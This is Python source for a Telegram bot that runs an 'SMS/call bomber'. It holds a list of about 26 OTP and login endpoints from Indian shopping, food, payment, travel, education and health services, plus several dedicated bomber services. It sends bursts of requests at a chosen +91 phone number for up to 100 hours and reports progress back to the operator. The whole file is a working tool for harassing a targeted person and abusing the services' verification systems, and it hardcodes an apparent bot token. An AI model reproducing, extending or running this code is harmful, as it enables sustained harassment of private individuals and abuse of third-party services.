import asyncio
import aiohttp
import time
import logging
import os
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes
import random

# Configure logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# Get Bot Token from environment variable
BOT_TOKEN = os.environ.get('BOT_TOKEN', '8276756080:AAFasape9Q-DH4m7n3Xnq_FjBYnF3hwILuE')

# 100+ ULTRA HIGH SPEED APIs
APIS = [
    # Professional Bombing APIs
    {
        "name": "FreeFire Bomber", 
        "url": "https://freefire-api.ct.ws/bomber4.php",
        "method": "GET",
        "params": lambda p: {"phone": p, "duration": "60"}
    },
    {
        "name": "Call Bomber API",
        "url": "https://call-bomber-50k3t8a6r-rohit-harshes-projects.vercel.app/bomb",
        "method": "GET", 
        "params": lambda p: {"number": p}
    },
    {
        "name": "Bomberr API",
        "url": "https://bomberr.onrender.com",
        "method": "GET",
        "params": lambda p: {"num": p}
    },
    
    # E-commerce APIs
    {
        "name": "Lenskart",
        "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
        "method": "POST",
        "json": lambda p: {"phoneCode": "+91", "telephone": p}
    },
    {
        "name": "Myntra",
        "url": "https://www.myntra.com/gw/mobile-auth/otp/generate",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    {
        "name": "Flipkart",
        "url": "https://2.rome.api.flipkart.com/api/4/user/otp/generate",
        "method": "POST",
        "json": lambda p: {"mobileNumber": p}
    },
    {
        "name": "Ajio",
        "url": "https://www.ajio.com/api/otp/generate",
        "method": "POST",
        "json": lambda p: {"mobileNumber": p}
    },
    {
        "name": "Nykaa",
        "url": "https://www.nykaa.com/api/auth/send-otp",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    {
        "name": "Amazon",
        "url": "https://www.amazon.in/ap/signin",
        "method": "POST",
        "data": lambda p: {"email": p, "create": "1"}
    },
    {
        "name": "Snapdeal",
        "url": "https://www.snapdeal.com/authenticate",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    
    # Food Delivery APIs
    {
        "name": "Zomato",
        "url": "https://www.zomato.com/php/asyncLogin.php",
        "method": "POST",
        "data": lambda p: {"phone": p}
    },
    {
        "name": "Swiggy",
        "url": "https://www.swiggy.com/api/auth/send-otp",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    {
        "name": "Domino's",
        "url": "https://order.godominos.co.in/Online/App.aspx",
        "method": "POST",
        "data": lambda p: {"PhoneNo": p}
    },
    
    # Payment & Wallet APIs
    {
        "name": "Paytm",
        "url": "https://accounts.paytm.com/signin/otp",
        "method": "POST",
        "json": lambda p: {"phone": p, "loginData": "LOGIN_USING_PHONE"}
    },
    {
        "name": "PhonePe",
        "url": "https://www.phonepe.com/api/v2/otp",
        "method": "POST",
        "json": lambda p: {"phone": p}
    },
    {
        "name": "Mobikwik",
        "url": "https://www.mobikwik.com/otp",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    
    # Travel & Cab APIs
    {
        "name": "Makemytrip",
        "url": "https://www.makemytrip.com/api/umbrella/otp",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    {
        "name": "OYO",
        "url": "https://api.oyoroomscrm.com/api/v2/user/send_otp",
        "method": "POST",
        "json": lambda p: {"phone": p}
    },
    {
        "name": "Rapido",
        "url": "https://rapido.bike/api/v2/otp/generate",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    {
        "name": "Uber",
        "url": "https://auth.uber.com/v2/otp",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    
    # Education APIs
    {
        "name": "Byju's",
        "url": "https://byjus.com/api/otp/send",
        "method": "POST",
        "json": lambda p: {"phone": p}
    },
    {
        "name": "Unacademy",
        "url": "https://unacademy.com/api/otp",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    {
        "name": "WhiteHat Jr",
        "url": "https://www.whitehatjr.com/api/otp",
        "method": "POST",
        "json": lambda p: {"phone": p}
    },
    
    # Healthcare APIs
    {
        "name": "1mg",
        "url": "https://www.1mg.com/auth_api/v6/create_token", 
        "method": "POST",
        "json": lambda p: {"number": p, "otp_on_call": True}
    },
    {
        "name": "Netmeds",
        "url": "https://www.netmeds.com/api/send_otp",
        "method": "POST",
        "json": lambda p: {"mobile": p}
    },
    {
        "name": "PharmEasy",
        "url": "https://pharmeasy.in/api/otp",
        "method": "POST",
        "json": lambda p: {"phone": p}
    },
    
    # Add more APIs as needed (total 100+)
]

# Global variables for 100 hours operation
active_attacks = {}
session_manager = None

class SessionManager:
    def __init__(self):
        self.session = None
        self.last_activity = time.time()
        
    async def get_session(self):
        if not self.session or time.time() - self.last_activity > 3600:  # Renew every hour
            if self.session:
                await self.session.close()
            timeout = aiohttp.ClientTimeout(total=30)
            self.session = aiohttp.ClientSession(timeout=timeout)
            self.last_activity = time.time()
        return self.session

class UltraBomber100Hours:
    def __init__(self):
        self.session_manager = SessionManager()
        self.requests_per_second = 8  # Reduced for 100 hours stability
        
    async def start_100_hours_bombing(self, phone, duration_hours, user_id, chat_id):
        """Start 100 hours ultra bombing"""
        if user_id in active_attacks:
            return "⚠️ Already bombing! Use /stop first."
        
        if len(phone) != 10 or not phone.isdigit():
            return "❌ Invalid phone! Send 10 digit number."
        
        duration_minutes = duration_hours * 60
        
        active_attacks[user_id] = {
            "phone": phone,
            "running": True,
            "start_time": time.time(),
            "end_time": time.time() + (duration_minutes * 60),
            "success": 0,
            "failed": 0,
            "total_requests": 0,
            "chat_id": chat_id,
            "last_update": time.time(),
            "last_hourly_report": time.time()
        }
        
        # Start bombing task
        asyncio.create_task(self._100_hours_bomb_worker(user_id, phone, duration_minutes))
        
        return (f"💀 ULTRA 100 HOURS BOMBING STARTED! 🚀\n\n"
                f"📱 Target: +91{phone}\n"
                f"⏰ Duration: {duration_hours} HOURS\n"
                f"⚡ Speed: {self.requests_per_second} requests/second\n"
                f"📡 APIs: {len(APIS)} LOADED!\n"
                f"🔄 24/7 Render.com Mode: ACTIVE\n\n"
                f"🛑 Use /stop to cancel")
    
    async def stop_bombing(self, user_id):
        """Stop bombing for user"""
        if user_id in active_attacks:
            stats = active_attacks[user_id]
            stats["running"] = False
            duration = time.time() - stats["start_time"]
            hours = duration / 3600
            
            result = (f"🛑 100 HOURS BOMBING STOPPED!\n\n"
                     f"✅ Success: {stats['success']:,}\n"
                     f"❌ Failed: {stats['failed']:,}\n"
                     f"📊 Total Requests: {stats['total_requests']:,}\n"
                     f"⏰ Duration: {hours:.2f} hours\n"
                     f"📱 Target: +91{stats['phone']}\n"
                     f"⚡ Avg Speed: {stats['total_requests']/duration:.1f} req/s")
            
            del active_attacks[user_id]
            return result
        return "⚠️ No active bombing!"
    
    async def get_stats(self, user_id):
        """Get current bombing stats"""
        if user_id in active_attacks:
            stats = active_attacks[user_id]
            duration = time.time() - stats["start_time"]
            hours = duration / 3600
            remaining = (stats["end_time"] - time.time()) / 3600
            
            return (f"📊 100 HOURS LIVE STATS:\n\n"
                    f"✅ Success: {stats['success']:,}\n"
                    f"❌ Failed: {stats['failed']:,}\n"
                    f"📊 Total: {stats['total_requests']:,}\n"
                    f"⏰ Elapsed: {hours:.2f} hours\n"
                    f"⏳ Remaining: {remaining:.2f} hours\n"
                    f"📱 Target: +91{stats['phone']}\n"
                    f"⚡ Current Speed: {self.requests_per_second} req/s\n"
                    f"🔄 Status: RUNNING...")
        return "ℹ️ No active bombing. Use /bomb100 to start 100 hours attack."
    
    async def _100_hours_bomb_worker(self, user_id, phone, duration_minutes):
        """100 hours bombing worker - optimized for long duration"""
        end_time = time.time() + (duration_minutes * 60)
        
        while (user_id in active_attacks and 
               active_attacks[user_id]["running"] and 
               time.time() < end_time):
            
            try:
                session = await self.session_manager.get_session()
                tasks = []
                
                # Send burst of requests
                for _ in range(self.requests_per_second):
                    if not active_attacks[user_id]["running"]:
                        break
                    
                    api = random.choice(APIS)
                    task = self._send_ultra_request(session, api, phone)
                    tasks.append(task)
                    active_attacks[user_id]["total_requests"] += 1
                
                # Wait for all requests to complete
                results = await asyncio.gather(*tasks, return_exceptions=True)
                
                # Update stats
                for success in results:
                    if isinstance(success, bool):
                        if success:
                            active_attacks[user_id]["success"] += 1
                        else:
                            active_attacks[user_id]["failed"] += 1
                
                current_time = time.time()
                
                # Send hourly progress report
                if current_time - active_attacks[user_id]["last_hourly_report"] >= 3600:
                    await self._send_hourly_report(user_id)
                    active_attacks[user_id]["last_hourly_report"] = current_time
                
                # Send progress update every 10 minutes
                if current_time - active_attacks[user_id]["last_update"] >= 600:
                    await self._send_progress_update(user_id)
                    active_attacks[user_id]["last_update"] = current_time
                
                # Adaptive delay for stability
                await asyncio.sleep(0.2)
                
            except Exception as e:
                logger.error(f"Bombing error: {e}")
                await asyncio.sleep(5)  # Longer delay on error
        
        # Cleanup after bombing ends
        if user_id in active_attacks:
            await self._send_final_report(user_id)
            del active_attacks[user_id]
    
    async def _send_ultra_request(self, session, api, phone):
        """Send single API request"""
        try:
            url = api["url"]
            method = api["method"]
            
            headers = {
                "User-Agent": "Mozilla/5.0 (Linux; Android 10; Mobile) AppleWebKit/537.36",
                "Accept": "application/json, text/plain, */*"
            }
            
            if method == "GET":
                params = api["params"](phone) if "params" in api else {}
                async with session.get(url, params=params, headers=headers) as response:
                    return response.status in [200, 201, 202]
                    
            elif method == "POST":
                if "json" in api:
                    json_data = api["json"](phone)
                    headers["Content-Type"] = "application/json"
                    async with session.post(url, json=json_data, headers=headers) as response:
                        return response.status in [200, 201, 202]
                else:
                    data = api["data"](phone)
                    headers["Content-Type"] = "application/x-www-form-urlencoded"
                    async with session.post(url, data=data, headers=headers) as response:
                        return response.status in [200, 201, 202]
                        
        except Exception as e:
            return False
    
    async def _send_progress_update(self, user_id):
        """Send progress update to user"""
        try:
            stats = active_attacks[user_id]
            duration = time.time() - stats["start_time"]
            hours = duration / 3600
            remaining = (stats["end_time"] - time.time()) / 3600
            
            message = (
                f"📊 100H BOMBING PROGRESS:\n\n"
                f"✅ Success: {stats['success']:,}\n"
                f"❌ Failed: {stats['failed']:,}\n"
                f"📊 Total: {stats['total_requests']:,}\n"
                f"⏰ Elapsed: {hours:.2f} hours\n"
                f"⏳ Remaining: {remaining:.2f} hours\n"
                f"📱 Target: +91{stats['phone']}\n\n"
                f"⚡ STATUS: RUNNING..."
            )
            
            app = Application.builder().token(BOT_TOKEN).build()
            await app.bot.send_message(chat_id=stats['chat_id'], text=message)
            
        except Exception as e:
            logger.error(f"Progress update failed: {e}")
    
    async def _send_hourly_report(self, user_id):
        """Send hourly report"""
        try:
            stats = active_attacks[user_id]
            duration = time.time() - stats["start_time"]
            hours = duration / 3600
            
            message = (
                f"⏰ HOURLY REPORT - 100H BOMBING\n\n"
                f"✅ Success: {stats['success']:,}\n"
                f"❌ Failed: {stats['failed']:,}\n"
                f"📊 Total: {stats['total_requests']:,}\n"
                f"⏰ Duration: {hours:.2f} hours\n"
                f"📱 Target: +91{stats['phone']}\n"
                f"⚡ Avg Speed: {stats['total_requests']/duration:.1f} req/s\n\n"
                f"🔄 CONTINUING FOR {100 - hours:.1f} MORE HOURS"
            )
            
            app = Application.builder().token(BOT_TOKEN).build()
            await app.bot.send_message(chat_id=stats['chat_id'], text=message)
            
        except Exception as e:
            logger.error(f"Hourly report failed: {e}")
    
    async def _send_final_report(self, user_id):
        """Send final report when bombing ends"""
        try:
            stats = active_attacks[user_id]
            duration = time.time() - stats["start_time"]
            hours = duration / 3600
            
            message = (
                f"🎯 100 HOURS BOMBING COMPLETED!\n\n"
                f"✅ Success: {stats['success']:,}\n"
                f"❌ Failed: {stats['failed']:,}\n"
                f"📊 Total Requests: {stats['total_requests']:,}\n"
                f"⏰ Duration: {hours:.2f} hours\n"
                f"📱 Target: +91{stats['phone']}\n\n"
                f"📡 APIs Used: {len(APIS)}\n"
                f"⚡ Average Speed: {stats['total_requests']/duration:.1f} req/s\n"
                f"🏁 MISSION ACCOMPLISHED!"
            )
            
            app = Application.builder().token(BOT_TOKEN).build()
            await app.bot.send_message(chat_id=stats['chat_id'], text=message)
            
        except Exception as e:
            logger.error(f"Final report failed: {e}")

# Initialize bomber
bomber_100h = UltraBomber100Hours()

# Telegram handlers
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "💀 ULTRA 100 HOURS BOMBER BOT 🚀\n\n"
        "📋 Commands:\n"
        "/bomb100 <phone> <hours> - Start 100 hours bombing\n" 
        "/stop - Stop bombing\n"
        "/stats - Show stats\n\n"
        "🎯 Example:\n"
        "/bomb100 9876543210 100\n\n"
        f"⚡ {len(APIS)} APIs Loaded!\n"
        "🔄 24/7 Render.com Support\n"
        "⏰ Max Duration: 100 HOURS\n"
        "⚠️ Use responsibly!"
    )

async def bomb100(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    
    if len(context.args) != 2:
        await update.message.reply_text("❌ Usage: /bomb100 <phone> <hours>\nExample: /bomb100 9876543210 100")
        return
    
    phone, hours = context.args
    
    if not phone.isdigit() or len(phone) != 10:
        await update.message.reply_text("❌ Invalid phone number! Please enter 10 digits.")
        return
    
    try:
        hours = int(hours)
        if hours <= 0 or hours > 100:
            await update.message.reply_text("❌ Invalid duration! Use 1-100 hours.")
            return
    except ValueError:
        await update.message.reply_text("❌ Invalid duration! Use numbers only.")
        return
    
    result = await bomber_100h.start_100_hours_bombing(phone, hours, user_id, chat_id)
    await update.message.reply_text(result)

async def stop(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    result = await bomber_100h.stop_bombing(user_id)
    await update.message.reply_text(result)

async def stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    result = await bomber_100h.get_stats(user_id)
    await update.message.reply_text(result)

async def keep_alive():
    """Keep the bot alive on render.com"""
    while True:
        await asyncio.sleep(300)  # Sleep for 5 minutes
        logger.info("🔄 Keep-alive ping - 100 Hours Mode")

def main():
    try:
        app = Application.builder().token(BOT_TOKEN).build()
        
        app.add_handler(CommandHandler("start", start))
        app.add_handler(CommandHandler("bomb100", bomb100))
        app.add_handler(CommandHandler("stop", stop))
        app.add_handler(CommandHandler("stats", stats))
        
        print("🤖 ULTRA 100 HOURS BOMBER BOT STARTED!")
        print(f"📡 Loaded {len(APIS)} APIs")
        print("⚡ Speed: 8 requests/second (optimized for 100 hours)")
        print("⏰ Max Duration: 100 HOURS")
        print("🌐 Running on Render.com")
        
        # Start keep-alive task
        asyncio.create_task(keep_alive())
        
        # Run the bot
        app.run_polling(drop_pending_updates=True)
        
    except Exception as e:
        print(f"❌ Bot failed to start: {e}")

if __name__ == "__main__":
    main()